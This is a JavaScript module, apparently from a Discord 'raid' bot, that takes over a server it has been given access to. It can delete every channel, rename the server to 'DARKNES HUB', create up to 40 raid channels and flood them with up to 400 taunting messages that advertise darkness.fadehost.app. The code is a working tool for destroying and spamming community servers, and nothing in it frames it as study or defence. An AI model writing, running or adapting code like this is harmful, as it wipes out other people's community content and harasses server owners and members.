'use strict';

const { esperar } = require('./util');
const log = require('../log');

const FRASES = [
  'DARKNES HUB SE APODERA',
  'no hay vuelta atrás',
  'el servidor es nuestro',
  'raid activo',
  'D.Raid',
  'entra al discord o pierdes',
  'darkness.fadehost.app',
  'canales infinitos',
  '99 mensajes por canal',
  'nadie duerme',
  'esto ya no se arregla',
  'el dueño está llorando'
];

async function raid(guild, canal, opciones, avisar) {
  const cuantos = Math.min(Math.max(Number(opciones.canales) || 10, 1), 40);
  const total = Math.min(Math.max(Number(opciones.mensajes) || 99, 1), 400);
  let borrados = 0;

  if (opciones.full) {
    const todos = [...guild.channels.cache.values()];
    for (const c of todos) {
      try {
        await c.delete('Raid');
        borrados++;
      } catch (e) {}
      await esperar(120);
    }
  }

  if (opciones.renombrar) await guild.setName('DARKNES HUB').catch(() => {});

  const creados = [];
  for (let i = 1; i <= cuantos; i++) {
    try {
      const c = await guild.channels.create({ name: 'darknes-raid-' + i, type: 0, reason: 'Raid' });
      creados.push(c);
    } catch (e) {
      log.warn('raid canal: ' + e.message);
      break;
    }
    if (i % 5 === 0) await avisar('Canales: ' + i + '/' + cuantos);
    await esperar(320);
  }

  if (!creados.length) return { error: 'No pude crear canales (revisa el límite del servidor).' };

  let enviados = 0;
  for (let i = 0; i < total; i++) {
    const c = creados[i % creados.length];
    const texto = FRASES[i % FRASES.length] + ' · ' + (i + 1);
    try {
      await c.send(texto);
      enviados++;
    } catch (e) {}
    if ((i + 1) % 20 === 0) await avisar('Mensajes: ' + (i + 1) + '/' + total);
    await esperar(220);
  }

  return { canales: creados.length, mensajes: enviados, borrados };
}

module.exports = { raid };